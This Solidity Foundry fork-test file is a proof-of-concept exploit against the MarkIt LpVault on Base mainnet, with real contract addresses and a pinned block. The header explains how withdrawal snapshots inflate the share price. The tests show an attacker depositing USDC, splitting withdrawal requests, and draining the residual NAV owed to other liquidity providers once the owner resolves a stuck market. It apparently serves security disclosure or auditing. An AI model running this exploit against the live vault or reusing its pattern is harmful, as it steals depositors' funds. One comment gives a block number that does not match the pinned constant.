// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

// Deployed-code Base fork harness for MarkIt (slug: markit)
// Run at fresh pinned block 77063942:
//   forge test --fork-url "$BASE_RPC" --fork-block-number 77063942 -vv
//
// Deployed contracts (Base mainnet, chain 8453):
//   MarketFactory 0xB86d5c873daaD15817b424f6d55d7641DAbb00E9
//   LpVault       0x86F5f2753dAB9a97CCAE9b6F4480eE07cad257d6
//   USDC          0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913
//   Active stuck market 0x7ee717a18900f7785a81ba7b65ab0b8e3850292f
//   (question: "Will the Baltimore Orioles beat the New York Yankees? (Sep 27, 2026)";
//    game canceled by rain; state=Open at pin, resolveTime passed; owner=LpVault)
//
// Bug: LpVault.requestWithdrawal() burns totalShares immediately and snapshots
// navPerShareAtRequest = currentNAV()/totalShares, but currentNAV() does NOT deduct the
// queue's unfulfilled USDC obligation. Sequential requests therefore snapshot a
// progressively inflated share price and the sum of owed USDC exceeds deposits.
// When the vault owner resolves/collects the single stuck active market, _processQueue()
// pays req8 first and then the inflated requests from remaining float, letting an
// unprivileged attacker drain the residual NAV belonging to other LPs.

interface Vm {
    function prank(address) external;
    function startPrank(address) external;
    function stopPrank() external;
    function warp(uint256) external;
    function deal(address, uint256) external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function decimals() external view returns (uint8);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface ILpVault {
    function owner() external view returns (address);
    function usdc() external view returns (address);
    function factory() external view returns (address);
    function totalShares() external view returns (uint256);
    function shares(address) external view returns (uint256);
    function depositTimestamp(address) external view returns (uint256);
    function float() external view returns (uint256);
    function totalDeployed() external view returns (uint256);
    function currentNAV() external view returns (uint256);
    function sharePrice() external view returns (uint256);
    function queueHead() external view returns (uint256);
    function withdrawalQueueLength() external view returns (uint256);
    function activeMarketCount() external view returns (uint256);
    function activeMarkets(uint256) external view returns (address);
    function minHoldingPeriod() external view returns (uint256);
    function deployRatioBps() external view returns (uint256);
    function withdrawalQueue(uint256) external view returns (address user, uint256 shares, uint256 requestedAt, uint256 navPerShareAtRequest, bool fulfilled);
    function getRequestPendingMarkets(uint256) external view returns (address[] memory);
    function deposit(uint256 usdcAmount) external;
    function requestWithdrawal(uint256 sharesToRedeem) external;
    function processQueue() external;
    function collect(address market) external;
    function resolveAndCollect(address market, uint8 outcome) external;
}

interface IMarketEngine {
    function owner() external view returns (address);
    function question() external view returns (string memory);
    function state() external view returns (uint8);
    function outcome() external view returns (uint8);
    function yesLiability() external view returns (uint256);
    function noLiability() external view returns (uint256);
    function accumulatedFees() external view returns (uint256);
    function totalLpShares() external view returns (uint256);
    function totalLpDeposited() external view returns (uint256);
    function engineUsdc() external view returns (uint256);
    function bettingCloseTime() external view returns (uint256);
    function resolveTime() external view returns (uint256);
    function resolve(uint8 outcome) external;
}

contract MarkItForkTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant VAULT   = 0x86F5f2753dAB9a97CCAE9b6F4480eE07cad257d6;
    address constant FACTORY = 0xB86d5c873daaD15817b424f6d55d7641DAbb00E9;
    address constant USDC    = 0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913;
    address constant TREASURY = 0xd2B2B53fAA19F0edb5e65DF243EE6A00DBA872FF;
    address constant STUCK   = 0x7eE717a18900f7785a81BA7b65Ab0B8e3850292F;
    address constant ATTACKER = address(0xA11CE);

    // Pinned block 76444485 values (Base, hash 0xb607ca02d646ca962c443efc99f145441b382a8651e2473d5c0e2b019177df68, ts 1798479272)
    uint256 constant PIN_BLOCK = 77063942;
    uint256 constant PIN_NAV = 4409891163;          // float 2,557,204 + totalDeployed 4,407,333,959 (6-dec USDC)
    uint256 constant PIN_TOTAL_SHARES = 1809641140840326057072;
    uint256 constant PIN_FLOAT = 2557204;
    uint256 constant PIN_DEPLOYED = 4407333959;
    uint256 constant PIN_MARKET_USDC = 4407333959;
    uint256 constant PIN_HOLDING_PERIOD = 345600;  // 4 days

    function setUp() public {
        require(block.chainid == 8453, "Base fork required");
        require(block.number == PIN_BLOCK, "pin 77063942");
    }

    function _wadMul(uint256 a, uint256 b) internal pure returns (uint256) { return (a * b) / 1e18; }
    function _fromWad(uint256 a) internal pure returns (uint256) { return a / 1e12; }

    function test_pinnedState_at77063942() public {
        ILpVault v = ILpVault(VAULT);
        IMarketEngine m = IMarketEngine(STUCK);
        require(v.owner() == 0x3161B79244ca5E128EbfaAE7F4a0B56D35900884, "vault owner");
        require(address(v.usdc()) == USDC, "usdc");
        require(v.totalShares() == PIN_TOTAL_SHARES, "totalShares pin");
        require(v.float() == PIN_FLOAT, "float pin");
        require(v.totalDeployed() == PIN_DEPLOYED, "deployed pin");
        require(v.currentNAV() == PIN_NAV, "nav pin");
        require(v.activeMarketCount() == 1, "one active market");
        require(v.activeMarkets(0) == STUCK, "active market = stuck");
        require(v.queueHead() == 8, "queueHead 8");
        require(v.withdrawalQueueLength() == 9, "queue len 9");
        require(v.minHoldingPeriod() == PIN_HOLDING_PERIOD, "4d holding");
        require(IERC20(USDC).balanceOf(VAULT) == PIN_FLOAT, "vault USDC bal");
        require(m.owner() == VAULT, "market owner vault");
        require(m.state() == 2, "market state Open (stale)");
        require(m.yesLiability() == 0 && m.noLiability() == 0, "zero liabilities");
        require(m.engineUsdc() == PIN_MARKET_USDC, "market USDC 4407.333959");
        require(m.resolveTime() <= block.timestamp, "resolve time passed");
        require(m.bettingCloseTime() <= block.timestamp, "close time passed");
        (address u8, uint256 s8,, uint256 nav8, bool f8) = v.withdrawalQueue(8);
        require(!f8, "req8 unfulfilled");
        require(u8 == 0x4C1aC315d2a33e503e1A56003894033038F9Ac0C, "req8 user");
        require(s8 == 19118999999999998164992, "req8 shares");
        require(nav8 == 211047103979472792, "req8 snapshot nav 0.211047");
        address[] memory pending = v.getRequestPendingMarkets(8);
        require(pending.length == 7, "req8 pending 7 markets");
        bool includesStuck = false;
        for (uint256 i = 0; i < pending.length; i++) if (pending[i] == STUCK) includesStuck = true;
        require(includesStuck, "req8 blocked by stuck market");
    }

    function test_ownerTriggerAndAttackerCannotResolveOrSkipQueue() public {
        ILpVault v = ILpVault(VAULT);
        // attacker cannot resolve market/vault or skip the blocked req8
        vm.prank(ATTACKER);
        (bool ok,) = address(v).call(abi.encodeWithSignature("resolveAndCollect(address,uint8)", STUCK, 1));
        require(!ok, "attacker resolveAndCollect must revert");
        vm.prank(ATTACKER);
        (ok,) = STUCK.call(abi.encodeWithSignature("resolve(uint8)", 1));
        require(!ok, "attacker market resolve must revert");

        vm.prank(ATTACKER);
        v.processQueue();
        require(v.queueHead() == 8, "processQueue blocked at req8");
        (, , , , bool f8) = v.withdrawalQueue(8);
        require(!f8, "req8 still unfulfilled");

        // owner trigger is a model change: prank the real vault owner EOA (0x3161...)
        address owner = v.owner();
        vm.prank(owner);
        v.resolveAndCollect(STUCK, 1); // no liabilities; outcome arbitrary
        (, , , , f8) = v.withdrawalQueue(8);
        require(f8, "req8 fulfilled by owner resolveAndCollect");
        require(v.activeMarketCount() == 0, "stuck market collected");
        require(v.totalDeployed() == 0, "deployed zero");
    }

    function test_exploit_queueSnapshotInflation_drainsRemainingLPs() public {
        ILpVault v = ILpVault(VAULT);
        IERC20 usdc = IERC20(USDC);
        uint256 X = 2500e6; // 2,500 USDC, 4-day lock

        // Fund attacker with model-change USDC from protocolTreasury EOA (does not touch vault/market state).
        require(usdc.balanceOf(TREASURY) >= X, "treasury has >=2500 USDC for model funding");
        vm.prank(TREASURY);
        usdc.transfer(ATTACKER, X);
        uint256 attackerStart = usdc.balanceOf(ATTACKER);
        require(attackerStart >= X, "attacker funded");

        vm.startPrank(ATTACKER);
        usdc.approve(VAULT, type(uint256).max);
        v.deposit(X);
        uint256 attackerShares = v.shares(ATTACKER);
        require(attackerShares > 0, "shares minted");
        vm.stopPrank();

        require(v.totalShares() == PIN_TOTAL_SHARES + attackerShares, "totalShares = S0 + A");
        require(v.currentNAV() == PIN_NAV + X, "nav = N0 + X");
        // Attacker cannot withdraw before the 4-day holding period.
        vm.prank(ATTACKER);
        (bool early,) = address(v).call(abi.encodeWithSignature("requestWithdrawal(uint256)", attackerShares));
        require(!early, "early request must revert (HoldingPeriodNotMet)");

        vm.warp(block.timestamp + PIN_HOLDING_PERIOD + 1);

        // Split the attacker's shares into 5 sequential requests. Each request snapshots a higher
        // navPerShareAtRequest because currentNAV() still includes prior queued claims.
        uint256 remaining = attackerShares;
        uint256 owedSum;
        uint256 prevSnapshot;
        for (uint256 i = 0; i < 5; i++) {
            uint256 chunk = remaining / (5 - i);
            if (i == 4) chunk = remaining;
            vm.prank(ATTACKER);
            v.requestWithdrawal(chunk);
            remaining -= chunk;
            uint256 idx = 9 + i;
            (address u, uint256 sh,, uint256 navSnap, bool ful) = v.withdrawalQueue(idx);
            require(u == ATTACKER && sh == chunk && !ful, "attacker request queued");
            require(navSnap > prevSnapshot, "snapshot nav inflates monotonically");
            prevSnapshot = navSnap;
            owedSum += _fromWad(_wadMul(sh, navSnap));
        }
        require(remaining == 0 && v.shares(ATTACKER) == 0, "all attacker shares queued");
        require(owedSum > X, "sum of owed USDC exceeds deposit (bug)");

        // Before the owner resolves the stuck market, processQueue cannot pay attacker.
        vm.prank(ATTACKER);
        v.processQueue();
        require(v.queueHead() == 8, "still blocked before owner trigger");
        require(usdc.balanceOf(ATTACKER) == attackerStart - X, "no payout before trigger");

        // Owner trigger: real owner EOA resolves/collects the stuck market; resolveAndCollect
        // internally calls _processQueue(), paying req8 then all attacker requests within 50 iterations.
        (address u8, uint256 s8,, uint256 nav8,) = v.withdrawalQueue(8);
        uint256 owed8 = _fromWad(_wadMul(s8, nav8));
        uint256 expectedResidual = PIN_NAV - owed8;
        address owner = v.owner();
        vm.prank(owner);
        v.resolveAndCollect(STUCK, 1);

        uint256 attackerEnd = usdc.balanceOf(ATTACKER);
        uint256 profit = attackerEnd > attackerStart ? attackerEnd - attackerStart : 0;
        require(v.float() == 0, "vault float fully drained");
        require(v.currentNAV() == 0, "vault NAV zero: remaining LPs wiped");
        require(v.totalShares() == PIN_TOTAL_SHARES, "remaining LPs still hold S0 shares with 0 backing");
        require(profit > 0, "attacker profit positive");
        // With 5 requests claims exceed total float after req8, so attacker captures all residual NAV.
        require(profit == expectedResidual, "attacker profit equals residual NAV stolen from other LPs");
        require(expectedResidual > 374e6, "residual > 374 USDC");
        require(usdc.balanceOf(VAULT) == 0, "vault USDC balance 0");
    }

    function testFuzz_queueClaimInflation(uint256 xUsdc, uint8 splitsSeed) public {
        // Bounded fuzz on deployed LpVault bytecode at pinned block.
        uint256 X = 1e6 + (xUsdc % 3000e6); // 1 .. 3000 USDC in 6-dec units
        uint256 k = 2 + (uint256(splitsSeed) % 4); // 2..5 splits
        ILpVault v = ILpVault(VAULT);
        IERC20 usdc = IERC20(USDC);

        uint256 treasuryBal = usdc.balanceOf(TREASURY);
        if (treasuryBal < X) return; // model funding bound (treasury holds ~4243 USDC at pin)

        vm.prank(TREASURY);
        usdc.transfer(ATTACKER, X);
        uint256 beforeDeposit = usdc.balanceOf(ATTACKER);
        vm.startPrank(ATTACKER);
        usdc.approve(VAULT, type(uint256).max);
        v.deposit(X);
        uint256 shares = v.shares(ATTACKER);
        vm.stopPrank();
        require(shares > 0, "shares minted");
        require(usdc.balanceOf(ATTACKER) == beforeDeposit - X, "deposit transferred");

        vm.warp(block.timestamp + PIN_HOLDING_PERIOD + 1);

        uint256 remaining = shares;
        uint256 owedSum;
        uint256 prevSnap;
        uint256 baseIdx = v.withdrawalQueueLength();
        for (uint256 i = 0; i < k; i++) {
            uint256 chunk = remaining / (k - i);
            if (i == k - 1) chunk = remaining;
            vm.prank(ATTACKER);
            v.requestWithdrawal(chunk);
            remaining -= chunk;
            (,,, uint256 navSnap,) = v.withdrawalQueue(baseIdx + i);
            require(navSnap >= prevSnap, "snapshot monotonic");
            if (i > 0) require(navSnap > prevSnap, "later snapshot inflated");
            prevSnap = navSnap;
            owedSum += _fromWad(_wadMul(chunk, navSnap));
        }
        require(v.shares(ATTACKER) == 0, "all shares requested");
        require(owedSum >= X, "claimed obligation >= deposit");
        require(owedSum > X, "inflated claim exceeds deposit");
        require(usdc.balanceOf(ATTACKER) == beforeDeposit - X, "no payout while req8 blocked");
    }
}
